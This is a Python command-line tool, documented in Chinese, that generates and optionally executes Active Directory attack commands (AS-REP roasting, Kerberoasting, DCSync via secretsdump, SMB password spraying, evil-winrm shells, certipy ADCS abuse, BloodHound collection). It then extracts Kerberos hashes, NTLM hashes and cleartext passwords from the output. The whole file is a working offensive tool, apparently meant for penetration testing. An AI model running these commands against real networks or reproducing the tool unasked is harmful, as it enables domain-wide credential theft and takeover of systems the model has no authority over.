#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""ad_post.py — AD 攻击命令构建 + 执行 + 结果解析（AS-REP/Kerberoast/secretsdump/DCSync/ADCS/BloodHound/SMB/WinRM）
默认只生成命令（--dry-run 等价）；加 --execute 才真正执行。输出 JSON。"""
import argparse, json, re, shutil, subprocess, sys

def build(a):
    d = a.domain or "CORP.LOCAL"; dc = a.dc or "10.0.0.1"; u = a.user or "user"; p = a.password or "pass"
    target = a.target or dc; userlist = a.users or "users.txt"; out = a.outdir or "out"
    cmds = {}
    cmds["asreproast"] = f'impacket-GetNPUsers {d}/ -usersfile {userlist} -format hashcat -outputfile {out}/asrep.txt -dc-ip {dc}'
    cmds["kerberoast"] = f'impacket-GetUserSPNs {d}/{u}:{p} -request -outputfile {out}/kerb.txt -dc-ip {dc}'
    cmds["secretsdump"] = f'impacket-secretsdump {d}/{u}:{p}@{target} -just-dc-ntlm -outputfile {out}/dcsync'
    cmds["dcsync_all"] = f'impacket-secretsdump {d}/{u}:{p}@{dc} -just-dc -outputfile {out}/dcsync_all'
    cmds["smb_enum"] = f'nxc smb {target} -u {u} -p {p} -d {d} --shares --users --groups'
    cmds["smb_spray"] = f'nxc smb {target} -u {userlist} -p {p} -d {d} --continue-on-success'
    cmds["winrm"] = f'nxc winrm {target} -u {u} -p {p} -d {d}'
    cmds["winrm_shell"] = f'evil-winrm -i {target} -u {u} -p {p}'
    cmds["certipy_find"] = f'certipy find -u {u}@{d} -p {p} -dc-ip {dc} -stdout'
    cmds["certipy_req"] = f'certipy req -u {u}@{d} -p {p} -ca {a.ca or "CORP-CA"} -template {a.template or "User"} -dc-ip {dc}'
    cmds["bloodhound"] = f'bloodhound-python -u {u} -p {p} -d {d} -ns {dc} -c All -op {out}/bh.zip'
    cmds["ldapsearch"] = f'ldapsearch -x -H ldap://{dc} -D {u}@{d} -w {p} -b "DC={d.split(".")[0].title()},DC={d.split(".")[-1].title()}" "(objectClass=user)" sAMAccountName'
    cmds["ldap_signing"] = f'nxc ldap {dc} -u {u} -p {p} -d {d} --find-delegation'
    return cmds

def parse_output(mode, stdout, stderr):
    text = (stdout or "") + "\n" + (stderr or "")
    findings = {"asrep": [], "kerb": [], "ntlm": [], "cleartext": [], "errors": []}
    findings["asrep"] = re.findall(r"\$krb5asrep\$[0-9]+\$[^\s:]+", text)
    findings["kerb"] = re.findall(r"\$krb5tgs\$[^\s]+", text)
    findings["ntlm"] = re.findall(r"^([^\s:]+:[0-9]+:[0-9a-f]{32}:[0-9a-f]{32}:::[^\s]+)", text, re.M)
    findings["cleartext"] = re.findall(r"(?:Password|password|pwd)\s*[:=]\s*([^\s,;]+)", text)
    findings["errors"] = [l.strip() for l in text.splitlines() if re.search(r"error|failed|denied|exception", l, re.I)][:10]
    return findings

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--mode", default="all", choices=["all", "asreproast", "kerberoast", "secretsdump", "dcsync", "smb", "winrm", "certipy", "bloodhound", "ldap", "ldap_signing"])
    ap.add_argument("--dc", default="10.0.0.1"); ap.add_argument("--domain", default="CORP.LOCAL"); ap.add_argument("--user", default="user"); ap.add_argument("--password", default="pass")
    ap.add_argument("--target"); ap.add_argument("--users", default="users.txt"); ap.add_argument("--ca", default="CORP-CA"); ap.add_argument("--template", default="User"); ap.add_argument("--outdir", default="out")
    ap.add_argument("--dry-run", action="store_true"); ap.add_argument("--execute", action="store_true"); ap.add_argument("--timeout", type=int, default=300); ap.add_argument("--json", action="store_true")
    a = ap.parse_args()
    cmds = build(a)
    select = {
        "asreproast": ["asreproast"], "kerberoast": ["kerberoast"], "secretsdump": ["secretsdump"], "dcsync": ["dcsync_all"],
        "smb": ["smb_enum"], "winrm": ["winrm", "winrm_shell"], "certipy": ["certipy_find", "certipy_req"],
        "bloodhound": ["bloodhound"], "ldap": ["ldapsearch", "ldap_signing"], "ldap_signing": ["ldap_signing"], "all": list(cmds.keys()),
    }[a.mode]
    selected = {k: cmds[k] for k in select}
    results = {}; findings_all = {}; missing = sorted({c.split()[0] for c in selected.values() if not shutil.which(c.split()[0])})
    if not a.dry_run and a.execute:
        for k, c in selected.items():
            try:
                r = subprocess.run(c, shell=True, capture_output=True, text=True, timeout=a.timeout)
                results[k] = {"exit": r.returncode, "stdout": r.stdout[:8000], "stderr": r.stderr[:2000]}
                findings_all[k] = parse_output(k, r.stdout, r.stderr)
            except Exception as e:
                results[k] = {"exit": -1, "error": str(e)}
    out = {"ok": True, "mode": a.mode, "dryRun": not a.execute, "target": a.dc, "commands": selected, "missingTools": missing, "results": results, "findings": findings_all}
    print(json.dumps(out, ensure_ascii=False, indent=2))
if __name__ == "__main__":
    try: sys.stdout.reconfigure(encoding="utf-8", errors="replace")
    except Exception: pass
    main()
